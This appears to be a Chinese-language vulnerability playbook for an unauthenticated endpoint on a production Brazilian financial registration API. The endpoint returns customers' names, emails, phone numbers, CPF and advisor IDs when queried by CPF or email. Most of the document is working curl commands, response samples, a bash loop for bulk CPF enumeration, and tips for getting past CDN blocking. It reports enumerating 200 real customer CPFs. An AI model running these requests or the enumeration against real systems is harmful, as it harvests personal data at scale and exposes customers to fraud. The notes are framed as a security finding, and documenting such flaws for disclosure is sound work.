# 生产 Cadastro 网关 pre-cadastro 端点匿名按 CPF/Email 读客户预注册 PII

## 结论
`GET https://<HOST>/api/v1/Cadastro/pre-cadastro?CPFCNPJ=<CPF>`（或 `?Email=<邮箱>`）
零凭据可用：命中返回 200 + 约 1997 B 的 `PreCadastroResponseDTO`（84 个字段），
含客户全名、主邮箱、手机 DDD/号码、CPF、所属投顾 id/分支机构、预注册时间。
未命中统一 404 + 24 B 文本 `Dados não encontrado.`，天然形成
「CPF 或邮箱 → 姓名 + 手机 + 投顾」的匿名查询面。

不需要 Cookie / JWT / `X-Hash` / `Origin` / `Referer`（三项缺失均实测 200）。
同主机 `GET /api/v1/Cliente/supervisor` 回 401 `{"redirecionarLogin":true}`，
证明是**该端点漏配授权**，不是整机无鉴权。

## 前置条件
- 主机公网 443 可达；.NET/ASP.NET Core 独立 API 网关，业务前缀 `/api/v1/Cadastro`。
- 零账号、零 Cookie、零 Authorization、零自定义签名头。
- 需要有**校验位合法的巴西 CPF**（公开 mod-11 算法可生成），或一个已知邮箱。
- 本机挂代理时：想走代理就显式指定；不想走必须 `--noproxy '*'`（requests 用 `trust_env=False`）。

## 1) 单点验证
```bash
HOST=<product>.production.api.<org>.systems

curl -sS --noproxy '*' -D _pre.hdr -o _pre.body \
  -H 'Accept: application/json' \
  -A 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36' \
  "https://$HOST/api/v1/Cadastro/pre-cadastro?CPFCNPJ=<11_DIGIT_CPF>"

grep -Ei 'HTTP/|content-type|content-length' _pre.hdr
python3 - <<'EOF'
import json
d = json.load(open('_pre.body'))
print('fields =', len(d))
print('keys  =', sorted(d)[:30])
# 关键字段：nmCliente / txEmailPrimario / idCpf /
#           telPrincipalDDD / telPrincipalNumero / telPrincipalTipo /
#           idAssessor / idFilialAssessor / dtPreCadastroPf
EOF
```

实测回显（200，PII 已脱敏）：
```
HTTP/2 200
content-type: application/json; charset=utf-8
content-length: 1997

{
  "txEmailPrimario": "<REDACTED>@gmail.com",
  "dtPreCadastroPf": "20XX-XX-XXTXX:XX:XX.XXX-03:00",
  "nmCliente": "<REDACTED> <REDACTED>",
  "idCpf": "<REDACTED>",
  "telPrincipalDDD": 11,
  "telPrincipalNumero": "<REDACTED>",
  "telPrincipalTipo": 3,
  "idFilialAssessor": 1,
  "idAssessor": 7690,
  ...
}
```

## 2) 阴性对照（必做）
```bash
curl -sS --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' \
  -H 'Accept: application/json' \
  "https://$HOST/api/v1/Cadastro/pre-cadastro?CPFCNPJ=65708551151"   # 程序生成、无豫注册
# → 404 24
# body: "Dados não encontrado."

curl -sS --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' \
  -H 'Accept: application/json' \
  "https://$HOST/api/v1/Cadastro/pre-cadastro?Email=no-such-user@example.com"
# → 404 24（同形）
```
| 结果 | 含义 |
|---|---|
| 200 + ~2KB JSON 对象 | 命中，记录存在（且无需任何鉴权） |
| 404 + 24B `Dados não encontrado.` | 该 CPF/邮箱无预注册记录（阴性，不是接口失效） |

## 3) 反向查询（Email → 姓名/手机/CPF）
```bash
curl -sS --noproxy '*' -H 'Accept: application/json' \
  "https://$HOST/api/v1/Cadastro/pre-cadastro?Email=<TARGET_EMAIL>"
# → 同一 DTO，200 + ~2KB
```

## 4) 交叉印证
```bash
curl -sS --noproxy '*' -H 'Accept: application/json' \
  "https://$HOST/api/v1/Cadastro/verificar-cadastro?CPF=<SAME_CPF>"
# → 200 118B
# {"existePreCadastro":false,"existeCliente":true,"nome":"<REDACTED>","email":"<REDACTED>"}
```
`nome` / `email` 与 pre-cadastro 一致 ⇒ 记录真实，排除测试数据 / 缓存串号。

## 5) 批量枚举
```bash
# cpfs.txt：每行一个校验位合法的 11 位 CPF
while read -r cpf; do
  code=$(curl -sS --noproxy '*' -o "r_${cpf}.json" -w '%{http_code}' --max-time 20 \
    -H 'Accept: application/json' \
    "https://$HOST/api/v1/Cadastro/pre-cadastro?CPFCNPJ=${cpf}")
  echo "$cpf $code"
  sleep 1.2
done < cpfs.txt | tee enum_results.jsonl

# 统计
awk '{print $2}' enum_results.jsonl | sort | uniq -c
```

实测规模（task#35 / finding#1603）：
- 输入：200 条**真实客户** CPF 名单（canon_clientes.csv）
- 结果：`stats={404:199, 200:1}`，耗时 235s（≈1.17s/请求）
- 命中率：0.5%，全程无 429 / 封禁
- 命中记录随后用 `verificar-cadastro` 交叉确认

命中率与名单来源强相关：随机生成 CPF 几乎全 404，不要据此判定端点失效。

## 6) 失败原因对照
| 现象 | 判断 |
|---|---|
| 403 + 约 440~450B `Access Denied` | Akamai 规则（缺 Origin/Referer 或 UA 不似浏览器）；本端点实测非必需，撞上就补 |
| 404 + 24B `Dados não encontrado.` | 该 CPF/邮箱无记录 → 阴性对照，换真实名单 |
| 404 但 body 是 HTML 或长度不符 | 路径前缀/大小写错（`Cadastro`），或该产品线未部署 |
| 200 但 body 是登录跳转 JSON | 环境已补业务鉴权（修复态） |
| 本机代理造出 200/404 | 加 `--noproxy '*'` / `trust_env=False` |

## 7) 边界
- 只读 GET；不写、不改、不做登录爆破。**不要**用该接口做撞库或接管（pre-cadastro 只读）。
- 返回的是真实客户 PII：入库/汇报/外发前把 `nmCliente`、`txEmailPrimario`、`telPrincipal*`、`idCpf` 全部替换为 `<REDACTED>`；只保留字段名、响应体积、命中统计。
- 定级依据：匿名按 CPF/邮箱取回姓名 + 手机 + 邮箱 + 投顾，构成可规模化的客户身份关联面 → high。

## 关联
- 同主机 `GET /swagger/vN/swagger.json` 匿名可读：`dotnet-swashbuckle-swagger-unauth-openapi-full-leak-cadastro`（先读 DTO，再逐个验证同族端点）。
- 同主机 `GET /api/v1/Cadastro/assessor` 匿名目录：`genial-plataforma-cadastro-assessor-unauth-directory-enum`（注意该端点需要 Origin/Referer，与本端点不同）。
- 同族打法：CPF/邮箱 → PII 的匿名查询面见 `sicoob-facaparte-cpf-pii-unauth`、`sifep-novoconcessoes-v1-unauth-cpf-cnpj-pii-lookup`。